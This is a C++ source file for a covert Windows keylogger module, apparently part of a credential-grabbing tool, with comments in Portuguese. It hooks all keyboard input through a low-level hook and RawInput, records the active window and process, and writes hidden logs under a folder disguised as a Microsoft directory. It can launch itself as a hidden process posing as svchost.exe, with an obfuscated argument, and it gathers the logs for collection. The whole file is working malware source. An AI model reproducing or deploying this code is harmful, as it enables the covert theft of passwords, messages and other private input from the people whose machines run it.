#include "keylogger.h"
#include "agent_naming.h"
#include "file_utils.h"

#include <windows.h>

#include <cstdio>
#include <iterator>
#include <string>

namespace {

HANDLE g_log = INVALID_HANDLE_VALUE;
SYSTEMTIME g_date = {};

std::wstring current_log_path() {
    SYSTEMTIME now = {};
    GetLocalTime(&now);
    if (now.wDay != g_date.wDay || now.wMonth != g_date.wMonth ||
        now.wYear != g_date.wYear) {
        if (g_log != INVALID_HANDLE_VALUE) CloseHandle(g_log);
        g_date = now;
        wchar_t name[64] = {};
        swprintf(name, std::size(name), L"keylog_%04u%02u%02u.txt",
                 now.wYear, now.wMonth, now.wDay);
        g_log = CreateFileW(
            join_path(keylog_directory(), name).c_str(), FILE_APPEND_DATA,
            FILE_SHARE_READ, nullptr, OPEN_ALWAYS, FILE_ATTRIBUTE_HIDDEN,
            nullptr);
    }
    return {};
}

void write_log(const std::string& text) {
    current_log_path();
    if (g_log == INVALID_HANDLE_VALUE || text.empty()) return;
    DWORD written = 0;
    WriteFile(g_log, text.data(), static_cast<DWORD>(text.size()),
              &written, nullptr);
}

// --- RawInput (WM_INPUT) ----------------------------------------------------
// A janela message-only e o registro do dispositivo ficam na mesma thread da
// bomba de mensagens de run_keylogger_service(): WM_INPUT so e entregue para
// a janela cujo dono e a thread que bombeia a fila. Nao ha thread nova.

// O mingw-w64 nao traz os USAGE_* do Windows SDK no winuser.h; os valores
// sao os mesmos da HID Usage Tables (HID_USAGE_PAGE_GENERIC = 0x01,
// HID_USAGE_GENERIC_KEYBOARD = 0x06, em hidusage.h).
#ifndef USAGE_PAGE_GENERIC
#define USAGE_PAGE_GENERIC ((USHORT)0x01)
#endif
#ifndef USAGE_GENERIC_KEYBOARD
#define USAGE_GENERIC_KEYBOARD ((USHORT)0x06)
#endif

const wchar_t kRawWindowClass[] = L"2PLAYERS_KeyLogRawWindow";
const ULONGLONG kRawDedupeWindow = 5000;      // ~5 ms, em microssegundos
const ULONGLONG kInjectedWindow = 500000;     // 500 ms, em microssegundos
const unsigned kRawCacheSize = 8;
const DWORD kRawFlagExtended = 1;
const DWORD kRawFlagBreak = 2;

HWND g_raw_window = nullptr;

struct raw_cache_entry {
    DWORD vk;
    DWORD flags;
    bool valid;
    ULONGLONG tick;
};

struct injected_entry {
    DWORD vk;
    bool valid;
    ULONGLONG tick;
};

raw_cache_entry g_raw_cache[kRawCacheSize] = {};
unsigned g_raw_cache_next = 0;
injected_entry g_injected_watch[kRawCacheSize] = {};
unsigned g_injected_next = 0;

// Timestamp no padrao de data ja usado no projeto
// ("%04u-%02u-%02u %02u:%02u"), aqui com segundos e milissegundos.
std::string log_timestamp() {
    SYSTEMTIME now = {};
    GetLocalTime(&now);
    char text[48] = {};
    sprintf(text, "%04u-%02u-%02u %02u:%02u:%02u.%03u",
            static_cast<unsigned>(now.wYear),
            static_cast<unsigned>(now.wMonth),
            static_cast<unsigned>(now.wDay),
            static_cast<unsigned>(now.wHour),
            static_cast<unsigned>(now.wMinute),
            static_cast<unsigned>(now.wSecond),
            static_cast<unsigned>(now.wMilliseconds));
    return text;
}

ULONGLONG monotonic_microseconds() {
    LARGE_INTEGER frequency = {};
    LARGE_INTEGER counter = {};
    if (!QueryPerformanceFrequency(&frequency) || frequency.QuadPart <= 0 ||
        !QueryPerformanceCounter(&counter)) {
        return GetTickCount64() * 1000ULL;
    }
    return static_cast<ULONGLONG>(
        (counter.QuadPart * 1000000ULL) / frequency.QuadPart);
}

void raw_cache_record(DWORD vk, DWORD flags) {
    raw_cache_entry& entry = g_raw_cache[g_raw_cache_next];
    g_raw_cache_next = (g_raw_cache_next + 1) % kRawCacheSize;
    entry.vk = vk;
    entry.flags = flags;
    entry.valid = true;
    entry.tick = monotonic_microseconds();
}

// true quando o LL hook ja registrou essa tecla (vk + flags) na janelinha.
bool raw_cache_recent(DWORD vk, DWORD flags) {
    const ULONGLONG now = monotonic_microseconds();
    for (unsigned index = 0; index < kRawCacheSize; ++index) {
        const raw_cache_entry& entry = g_raw_cache[index];
        if (!entry.valid || entry.vk != vk) continue;
        if (now < entry.tick || now - entry.tick > kRawDedupeWindow) continue;
        if (entry.flags == flags) return true;
    }
    return false;
}

void injected_watch_record(DWORD vk) {
    injected_entry& entry = g_injected_watch[g_injected_next];
    g_injected_next = (g_injected_next + 1) % kRawCacheSize;
    entry.vk = vk;
    entry.valid = true;
    entry.tick = monotonic_microseconds();
}

// O hook ignora eventos injetados de proposito; o RawInput tambem precisa
// ignora-los, senao SendInput/automacao voltaria a poluir o log.
bool injected_watch_recent(DWORD vk) {
    const ULONGLONG now = monotonic_microseconds();
    for (unsigned index = 0; index < kRawCacheSize; ++index) {
        const injected_entry& entry = g_injected_watch[index];
        if (!entry.valid || entry.vk != vk) continue;
        if (now < entry.tick || now - entry.tick > kInjectedWindow) continue;
        return true;
    }
    return false;
}

DWORD hook_key_flags(const KBDLLHOOKSTRUCT& key) {
    return (key.flags & LLKHF_EXTENDED) ? kRawFlagExtended : 0;
}

DWORD raw_key_flags(const RAWKEYBOARD& key) {
    DWORD flags = 0;
    if (key.Flags & RI_KEY_E0) flags |= kRawFlagExtended;
    if (key.Flags & RI_KEY_BREAK) flags |= kRawFlagBreak;
    return flags;
}

void handle_raw_input(LPARAM lparam) {
    const HRAWINPUT input = reinterpret_cast<HRAWINPUT>(lparam);
    UINT size = 0;
    if (GetRawInputData(input, RID_INPUT, nullptr, &size,
                        sizeof(RAWINPUTHEADER)) != 0) {
        return;
    }
    if (size < sizeof(RAWINPUTHEADER) || size > sizeof(RAWINPUT)) return;

    RAWINPUT raw = {};
    UINT copied = size;
    if (GetRawInputData(input, RID_INPUT, &raw, &copied,
                        sizeof(RAWINPUTHEADER)) != size) {
        return;
    }
    if (raw.header.dwType != RIM_TYPEKEYBOARD) return;

    const RAWKEYBOARD& key = raw.data.keyboard;
    if (key.VKey == 0xFF) return;   // VK__none_: evento sem tecla fisica
    if (injected_watch_recent(key.VKey)) return;

    char line[192] = {};
    if (key.Flags & RI_KEY_BREAK) {
        // Soltura: so o marcador curto. O texto da tecla ja saiu pelo hook.
        sprintf(line, "[raw] up vk=0x%02X ts=%s\r\n",
                static_cast<unsigned>(key.VKey), log_timestamp().c_str());
        write_log(line);
        return;
    }
    if (raw_cache_recent(key.VKey, raw_key_flags(key))) return;
    sprintf(line, "[raw] vk=0x%02X make=0x%02X flags=0x%02X ts=%s\r\n",
            static_cast<unsigned>(key.VKey),
            static_cast<unsigned>(key.MakeCode),
            static_cast<unsigned>(key.Flags), log_timestamp().c_str());
    write_log(line);
}

LRESULT CALLBACK raw_window_proc(HWND window, UINT message, WPARAM wparam,
                                 LPARAM lparam) {
    switch (message) {
        case WM_INPUT:
            handle_raw_input(lparam);
            // O DefWindowProc e obrigatorio no WM_INPUT para a limpeza do
            // buffer que o sistema mantem para a mensagem.
            DefWindowProcW(window, message, wparam, lparam);
            return 0;
        case WM_INPUT_DEVICE_CHANGE:
            return 0;
        default:
            return DefWindowProcW(window, message, wparam, lparam);
    }
}

bool raw_input_start() {
    const HINSTANCE instance = GetModuleHandleW(nullptr);
    WNDCLASSEXW window_class = {};
    window_class.cbSize = sizeof(window_class);
    window_class.lpfnWndProc = raw_window_proc;
    window_class.hInstance = instance;
    window_class.lpszClassName = kRawWindowClass;
    if (!RegisterClassExW(&window_class) &&
        GetLastError() != ERROR_CLASS_ALREADY_EXISTS) {
        return false;
    }
    g_raw_window = CreateWindowExW(0, kRawWindowClass, L"", 0, 0, 0, 0, 0,
                                   HWND_MESSAGE, nullptr, instance, nullptr);
    if (!g_raw_window) return false;

    RAWINPUTDEVICE device = {};
    device.usUsagePage = USAGE_PAGE_GENERIC;
    device.usUsage = USAGE_GENERIC_KEYBOARD;
    device.dwFlags = RIDEV_INPUTSINK | RIDEV_DEVNOTIFY;
    device.hwndTarget = g_raw_window;
    if (!RegisterRawInputDevices(&device, 1, sizeof(device))) return false;
    return true;
}

void raw_input_stop() {
    if (!g_raw_window) return;
    RAWINPUTDEVICE device = {};
    device.usUsagePage = USAGE_PAGE_GENERIC;
    device.usUsage = USAGE_GENERIC_KEYBOARD;
    device.dwFlags = RIDEV_REMOVE;
    device.hwndTarget = nullptr;
    RegisterRawInputDevices(&device, 1, sizeof(device));
    DestroyWindow(g_raw_window);
    g_raw_window = nullptr;
    UnregisterClassW(kRawWindowClass, GetModuleHandleW(nullptr));
}

std::string window_context() {
    HWND window = GetForegroundWindow();
    if (!window) return {};
    wchar_t title[1024] = {};
    GetWindowTextW(window, title, std::size(title));

    DWORD process_id = 0;
    GetWindowThreadProcessId(window, &process_id);
    std::wstring process;
    HANDLE handle = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
                                process_id);
    if (handle) {
        wchar_t path[32768] = {};
        DWORD size = std::size(path);
        if (QueryFullProcessImageNameW(handle, 0, path, &size)) {
            const std::wstring full(path, size);
            const size_t separator = full.find_last_of(L"\\/");
            process = separator == std::wstring::npos
                ? full
                : full.substr(separator + 1);
        }
        CloseHandle(handle);
    }
    return "\r\n[window=" + narrow_utf8(process) + "|" +
           narrow_utf8(title) + "]\r\n";
}

std::string key_name(DWORD virtual_key, DWORD scan_code,
                     bool extended) {
    wchar_t name[128] = {};
    LONG lparam = static_cast<LONG>(scan_code << 16);
    if (extended) lparam |= 1 << 24;
    GetKeyNameTextW(lparam, name, std::size(name));
    if (name[0]) return narrow_utf8(name);
    return "VK_" + std::to_string(virtual_key);
}

std::string translate_key(const KBDLLHOOKSTRUCT& key) {
    BYTE keyboard[256] = {};
    GetKeyboardState(keyboard);
    wchar_t buffer[16] = {};
    const HKL layout = GetKeyboardLayout(0);
    const int count = ToUnicodeEx(
        key.vkCode, key.scanCode, keyboard, buffer,
        static_cast<int>(std::size(buffer)), 0, layout);

    const bool control = (GetKeyState(VK_CONTROL) & 0x8000) != 0;
    const bool alt = (GetKeyState(VK_MENU) & 0x8000) != 0;
    if (count > 0 && !control && !alt) {
        return narrow_utf8(std::wstring(buffer, count));
    }

    std::string output;
    if (control) output += "[Ctrl+";
    if (alt) output += "[Alt+";
    output += key_name(key.vkCode, key.scanCode,
                       (key.flags & LLKHF_EXTENDED) != 0);
    if (control || alt) output += "]";
    return output;
}

LRESULT CALLBACK keyboard_callback(int code, WPARAM message,
                                   LPARAM data) {
    if (code == HC_ACTION &&
        (message == WM_KEYDOWN || message == WM_SYSKEYDOWN)) {
        const KBDLLHOOKSTRUCT* key =
            reinterpret_cast<const KBDLLHOOKSTRUCT*>(data);
        if (key->flags & LLKHF_INJECTED) {
            // Injetado: o hook ignora de proposito; sinaliza ao RawInput
            // para nao ressuscitar o evento no log.
            injected_watch_record(key->vkCode);
        } else {
            // Guarda para o WM_INPUT correspondente nao duplicar a tecla.
            raw_cache_record(key->vkCode, hook_key_flags(*key));
            std::string output;
            switch (key->vkCode) {
                case VK_RETURN:
                    output = "\r\n";
                    break;
                case VK_TAB:
                    output = "\t";
                    break;
                case VK_BACK:
                    output = "[Backspace]";
                    break;
                case VK_ESCAPE:
                    output = "[Esc]";
                    break;
                case VK_LEFT:
                    output = "[Left]";
                    break;
                case VK_RIGHT:
                    output = "[Right]";
                    break;
                case VK_UP:
                    output = "[Up]";
                    break;
                case VK_DOWN:
                    output = "[Down]";
                    break;
                default:
                    output = translate_key(*key);
                    break;
            }
            write_log(output);
            static ULONGLONG last_context = 0;
            const ULONGLONG now = GetTickCount64();
            if (key->vkCode == VK_RETURN ||
                last_context == 0 || now - last_context > 60000) {
                write_log(window_context());
                last_context = now;
            }
        }
    }
    return CallNextHookEx(nullptr, code, message, data);
}

}  // namespace

std::wstring keylog_directory() {
    const std::wstring local = get_known_folder(CSIDL_LOCAL_APPDATA);
    if (local.empty()) return {};
    const std::wstring directory =
        join_path(local, L"Microsoft\\Windows\\KeyLogs");
    ensure_directory(directory);
    SetFileAttributesW(directory.c_str(), FILE_ATTRIBUTE_HIDDEN);
    return directory;
}

bool start_keylog_process(const std::wstring& executable_path,
                          const wchar_t* arguments) {
    if (!file_exists(executable_path)) return false;
    const size_t separator = executable_path.find_last_of(L"\\/");
    const std::wstring executable_name =
        separator == std::wstring::npos
            ? executable_path
            : executable_path.substr(separator + 1);
    const bool disguised =
        _wcsicmp(executable_name.c_str(), L"svchost.exe") == 0;
    std::wstring command = L"\"" + executable_path + L"\"";
    if (disguised) {
        SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", L"keylog");
        command += XOBFW(L" -k NetworkService");
    } else if (arguments && *arguments) {
        command += L" ";
        command += arguments;
    }
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    const bool started = CreateProcessW(
        executable_path.c_str(), command.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, nullptr, &startup, &process) != FALSE;
    if (started) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    }
    if (disguised) {
        SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", nullptr);
    }
    return started;
}

int run_keylogger_service() {
    const std::wstring mutex_nome = naming::mutex_name(L"KeyLog");
    HANDLE mutex = CreateMutexW(nullptr, FALSE, mutex_nome.c_str());
    if (!mutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        if (mutex) CloseHandle(mutex);
        return 0;
    }

    current_log_path();
    HHOOK hook = SetWindowsHookExW(WH_KEYBOARD_LL, keyboard_callback,
                                    GetModuleHandleW(nullptr), 0);
    if (!hook) {
        CloseHandle(mutex);
        return 1;
    }

    // RawInput na mesma thread da bomba de mensagens. Falhou? O keylogger
    // continua apenas com o hook, mas fica registrado no log.
    if (!raw_input_start()) {
        raw_input_stop();
        write_log("rawinput=off\r\n");
    }

    const std::wstring stop_nome = naming::mutex_name(L"KeyLogStop");
    HANDLE stop_event = CreateEventW(nullptr, FALSE, FALSE, stop_nome.c_str());
    if (stop_event) ResetEvent(stop_event);
    MSG message = {};
    for (;;) {
        const DWORD wait = MsgWaitForMultipleObjects(
            stop_event ? 1 : 0,
            stop_event ? &stop_event : nullptr, FALSE, 1000,
            QS_ALLINPUT);
        if (stop_event && wait == WAIT_OBJECT_0) break;
        while (PeekMessageW(&message, nullptr, 0, 0, PM_REMOVE)) {
            if (message.message == WM_QUIT) goto message_loop_done;
            TranslateMessage(&message);
            DispatchMessageW(&message);
        }
    }

message_loop_done:
    raw_input_stop();
    UnhookWindowsHookEx(hook);
    if (stop_event) CloseHandle(stop_event);
    if (g_log != INVALID_HANDLE_VALUE) CloseHandle(g_log);
    CloseHandle(mutex);
    return 0;
}

bool stop_keylogger_service() {
    const std::wstring stop_nome = naming::mutex_name(L"KeyLogStop");
    HANDLE event = OpenEventW(EVENT_MODIFY_STATE, FALSE, stop_nome.c_str());
    if (!event) return false;
    const bool signaled = SetEvent(event) != FALSE;
    CloseHandle(event);
    return signaled;
}

size_t collect_keylogs_from(const std::wstring& source_dir,
                            const std::wstring& out_dir) {
    if (!directory_exists(source_dir)) return 0;
    return copy_directory(source_dir, join_path(out_dir, L"keylog"));
}

size_t collect_keylogs(const std::wstring& out_dir) {
    return collect_keylogs_from(keylog_directory(), out_dir);
}
